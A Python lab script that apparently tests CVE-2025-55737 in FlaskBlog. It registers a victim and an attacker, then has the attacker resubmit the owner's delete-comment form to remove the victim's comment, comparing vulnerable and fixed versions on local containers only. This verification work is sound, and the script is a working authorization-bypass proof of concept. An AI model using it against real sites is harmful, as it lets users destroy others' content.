"""CVE-2025-55737 (GHSA-6hp9-jv2f-88wr): can one user delete another user's comment in FlaskBlog?

    python -I -X utf8 test_flaskblog.py http://127.0.0.1:18301     # 2.8.0, vulnerable
    python -I -X utf8 test_flaskblog.py http://127.0.0.1:18302     # 3.0.0, fixed

The same steps run on both versions. Field names are read from the app's own forms, never guessed,
and the attack reuses the exact fields of the delete form that the comment's owner is shown.
Results come from the victim's page and the app's database, never from a status code.
"""

import argparse
import html.parser
import http.cookiejar
import json
import re
import secrets
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

CONTAINERS = {18301: "idorlab-flaskblog-vuln", 18302: "idorlab-flaskblog-fixed"}

# Runs inside the container. Both versions keep these columns in the same order.
DB_READER = """
import json, os, sqlite3
def rows(paths, sql):
    path = next(p for p in paths if os.path.exists(p))
    with sqlite3.connect(f"file:{path}?mode=ro", uri=True) as db:
        return db.execute(sql).fetchall()
one = "/app/instance/flaskblog.db"
print(json.dumps({
    "users": [[r[1], r[5]] for r in rows([one, "/app/db/users.db"], "select * from users")],
    "comments": [r[:4] for r in rows([one, "/app/db/comments.db"], "select * from comments")],
}))
"""


class Inconclusive(Exception):
    pass


def need(condition, message):
    if not condition:
        raise Inconclusive(message)


def norm(name):
    """commentDeleteButton and comment_delete_button are the same field to this test."""
    return (name or "").replace("_", "").lower()


class FormParser(html.parser.HTMLParser):
    """Collect each form as {field name: default value}; submit buttons are listed separately."""

    def __init__(self, page):
        super().__init__()
        self.forms, self.form = [], None
        self.feed(page)

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            self.form = {"fields": {}, "buttons": []}
            self.forms.append(self.form)
        elif self.form and attrs.get("name"):
            if tag == "button":
                self.form["buttons"].append(attrs["name"])
            elif tag in ("input", "textarea", "select"):
                self.form["fields"][attrs["name"]] = attrs.get("value") or ""

    def handle_endtag(self, tag):
        if tag == "form":
            self.form = None


def find_form(page, *wanted):
    for form in FormParser(page).forms:
        if set(wanted) <= {norm(n) for n in [*form["fields"], *form["buttons"]]}:
            return form
    return None


def filled(form, values):
    """The form's own fields, hidden CSRF token included, with the given values typed in."""
    return {name: values.get(norm(name), default) for name, default in form["fields"].items()}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args):
        return None


class Browser:
    """One separate session with its own cookies."""

    def __init__(self, base):
        self.base = base
        cookies = urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
        no_proxy = urllib.request.ProxyHandler({})
        self.reader = urllib.request.build_opener(no_proxy, cookies)
        self.sender = urllib.request.build_opener(no_proxy, cookies, NoRedirect)

    def _open(self, opener, path, data=None, headers=None):
        url = urllib.parse.urljoin(self.base, path)
        request = urllib.request.Request(
            url, data, {"Accept-Language": "en", "Referer": url, **(headers or {})}
        )
        try:
            response = opener.open(request, timeout=30)
        except urllib.error.HTTPError as error:
            response = error
        with response:
            body = response.read().decode("utf-8", "replace")
            return response.status, response.headers.get("Location"), body

    def get(self, path):
        return self._open(self.reader, path)[2]

    def post(self, path, fields, file_field=None):
        """Submit a form without following the redirect. Returns (status, Location)."""
        if file_field:
            boundary = secrets.token_hex(16)
            parts = [
                f'--{boundary}\r\nContent-Disposition: form-data; name="{n}"\r\n\r\n{v}\r\n'
                for n, v in fields.items()
            ]
            parts.append(
                f'--{boundary}\r\nContent-Disposition: form-data; name="{file_field}"; '
                f'filename="banner.png"\r\nContent-Type: image/png\r\n\r\nlab\r\n--{boundary}--\r\n'
            )
            data, kind = "".join(parts), f"multipart/form-data; boundary={boundary}"
        else:
            data, kind = urllib.parse.urlencode(fields), "application/x-www-form-urlencoded"
        return self._open(self.sender, path, data.encode(), {"Content-Type": kind})[:2]


class Lab:
    def __init__(self, base, container):
        self.base, self.container = base, container

    def database(self):
        result = subprocess.run(
            ["docker", "exec", self.container, "python", "-c", DB_READER],
            capture_output=True, text=True, timeout=30,
        )
        need(result.returncode == 0, f"database read failed: {result.stderr.strip()[-300:]}")
        return json.loads(result.stdout)

    def comment(self, text):
        """The comment's database row [id, post id, text, author], or None. Matched by its unique
        text because 2.8.0 can hand out the same comment id again after a deletion."""
        return next((c for c in self.database()["comments"] if c[2] == text), None)

    def wait_until_ready(self):
        for _ in range(30):
            try:
                if find_form(Browser(self.base).get("/signup"), "username", "passwordconfirm"):
                    return
            except OSError:
                pass
            time.sleep(1)
        raise Inconclusive("the app did not serve its signup form")

    def new_user(self, role):
        """Real signup, then a real login in a fresh session. The password is never printed."""
        name, password = f"{role}{secrets.token_hex(4)}", secrets.token_urlsafe(18)
        values = {
            "username": name, "email": f"{name}@example.invalid",
            "password": password, "passwordconfirm": password,
        }
        browser = Browser(self.base)
        form = find_form(browser.get("/signup"), *values)
        need(form, "signup form not found")
        status, _ = browser.post("/signup", filled(form, values))
        rows = [u for u in self.database()["users"] if u[0] == name]
        need(rows == [[name, "user"]], f"signup (HTTP {status}) did not create an ordinary user")

        browser = Browser(self.base)
        login = "/login/redirect=&"
        form = find_form(browser.get(login), "username", "password")
        need(form, "login form not found")
        browser.post(login, filled(form, values))
        need(not find_form(browser.get(login), "username", "password"), f"{role} login failed")
        print(f"  {role}: {name}, role=user in database, signup HTTP {status}, logged in")
        browser.name = name
        return browser


def write_post(victim, tag):
    for path in ("/createpost", "/create-post"):
        form = find_form(victim.get(path), "posttitle", "postcontent", "postbanner")
        if form:
            break
    need(form, "create post form not found")
    fields = filled(form, {
        "posttitle": f"Lab post {tag}", "posttags": "lab", "postcategory": "Code",
        "postabstract": "Abstract for the local lab test. ".ljust(160, "x"),
        "postcontent": f"Made-up post {tag} for the local access control lab. ".ljust(80, "x"),
    })
    banner = next(n for n in fields if norm(n) == "postbanner")
    del fields[banner]
    status, _ = victim.post(path, fields, file_field=banner)
    links = set(re.findall(r'href="(/post/[^"]+)"', victim.get(f"/dashboard/{victim.name}")))
    need(len(links) == 1, f"creating the post failed (HTTP {status}, {len(links)} posts found)")
    # Follow the redirect to the canonical address; forms on the page post back to it.
    return f"/post/lab-post-{tag}-{links.pop().removeprefix('/post/')}"


def write_comment(lab, browser, post_url, label):
    text = f"{label} comment {secrets.token_hex(8)} for the local lab"
    form = find_form(browser.get(post_url), "comment", "csrftoken")
    need(form, f"{browser.name} is not offered the comment form")
    browser.post(post_url, filled(form, {"comment": text}))
    row = lab.comment(text)
    need(row and row[3] == browser.name, f"{browser.name} could not write a comment")
    return row


def delete_form(page, comment_id):
    """The delete form the app shows for this comment, or None if it offers none."""
    for form in FormParser(page).forms:
        fields = {norm(n): v for n, v in form["fields"].items()}
        if fields.get("commentid") == str(comment_id):
            if "commentdeletebutton" in map(norm, form["buttons"]):
                return form
    return None


def delete_request(form, csrf_token):
    """What a browser sends when that form's delete button is clicked."""
    fields = {n: csrf_token if norm(n) == "csrftoken" else v for n, v in form["fields"].items()}
    return {**fields, form["buttons"][0]: ""}


def csrf_token(form):
    return next(v for n, v in form["fields"].items() if norm(n) == "csrftoken")


def shown(fields):
    return " ".join(f"{n}={'<token>' if norm(n) == 'csrftoken' else repr(v)}" for n, v in fields.items())


def state(lab, victim, post_url, comment):
    """(in database, on the victim's page), read separately."""
    return bool(lab.comment(comment[2])), comment[2] in victim.get(post_url)


def say(present):
    return f"database={'present' if present[0] else 'GONE'}, victim's page={'present' if present[1] else 'GONE'}"


GONE, PRESENT = (False, False), (True, True)


def run(lab):
    print("SETUP")
    lab.wait_until_ready()
    victim, attacker = lab.new_user("victim"), lab.new_user("attacker")
    post_url = write_post(victim, secrets.token_hex(4))
    print(f"  victim's post: {post_url}")
    first = write_comment(lab, victim, post_url, "control")
    second = write_comment(lab, victim, post_url, "target")
    # Also proves the attacker's session and CSRF token are accepted on this very page.
    bystander = write_comment(lab, attacker, post_url, "bystander")
    for label, row in (("control", first), ("target", second), ("bystander", bystander)):
        print(f"  {label} comment: id={row[0]} author={row[3]}")

    print("CHECK 1 owner control: the victim deletes their own control comment")
    before = state(lab, victim, post_url, first)
    form = delete_form(victim.get(post_url), first[0])
    need(form, "the owner is not offered a delete form")
    fields = delete_request(form, csrf_token(form))
    owner_reply = victim.post(post_url, fields)
    after = state(lab, victim, post_url, first)
    print(f"  before : {say(before)}")
    print(f"  request: victim POST {shown(fields)} -> HTTP {owner_reply[0]} {owner_reply[1]}")
    print(f"  after  : {say(after)}")
    need(before == PRESENT and after == GONE, "the owner could not delete their own comment")
    need(state(lab, victim, post_url, second) == PRESENT, "the target comment vanished too early")
    print("CHECK 1 owner control: WORKED")

    print("CHECK 2 attack: the attacker sends the same request for the victim's target comment")
    victim_form = delete_form(victim.get(post_url), second[0])
    need(victim_form, "the owner is not offered a delete form for the target comment")
    page = attacker.get(post_url)
    offered = delete_form(page, second[0]) is not None
    before = state(lab, victim, post_url, second)
    fields = delete_request(victim_form, csrf_token(find_form(page, "comment", "csrftoken")))
    reply = attacker.post(post_url, fields)
    after = state(lab, victim, post_url, second)
    print(f"  before : {say(before)}; delete button shown to attacker: {offered}")
    print(f"  request: attacker POST {shown(fields)} -> HTTP {reply[0]} {reply[1]}")
    print(f"  after  : {say(after)}")
    need(before == PRESENT, "the target comment was not there before the attack")
    need(after in (GONE, PRESENT), "the database and the victim's page disagree")
    if after == PRESENT:
        # "Nothing happened" only counts if the request itself was good: the attacker must have got
        # past CSRF, and the owner must be able to delete this same comment with the same fields.
        need(reply == owner_reply, "the attacker's request was not handled like the owner's")
        victim.post(post_url, delete_request(victim_form, csrf_token(victim_form)))
        final = state(lab, victim, post_url, second)
        print(f"  replay : same fields sent by the victim -> {say(final)}")
        need(final == GONE, "the same request failed for the owner too")
    verdict = "VULNERABLE" if after == GONE else "BLOCKED"
    print(f"CHECK 2 attack: {verdict}")

    other = state(lab, victim, post_url, bystander)
    need(other == PRESENT, "an unrelated comment disappeared")
    print(f"CHECK 3 state check: {verdict} (after the attack: {say(after)}; unrelated comment still present)")
    return verdict


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("base_url")
    base = parser.parse_args().base_url.rstrip("/") + "/"
    url = urllib.parse.urlsplit(base)
    if url.scheme != "http" or url.hostname != "127.0.0.1" or url.port not in CONTAINERS:
        parser.error("only the lab containers are allowed: http://127.0.0.1:18301 or :18302")
    container = CONTAINERS[url.port]
    print(f"TARGET {base} ({container})")
    started = time.monotonic()
    try:
        verdict = run(Lab(base, container))
    except (Inconclusive, OSError, subprocess.SubprocessError) as error:
        verdict = "INCONCLUSIVE"
        print(f"  problem: {error}")
    print(f"VERDICT {container}: {verdict} ({time.monotonic() - started:.1f}s)")
    return 2 if verdict == "INCONCLUSIVE" else 0


if __name__ == "__main__":
    sys.exit(main())
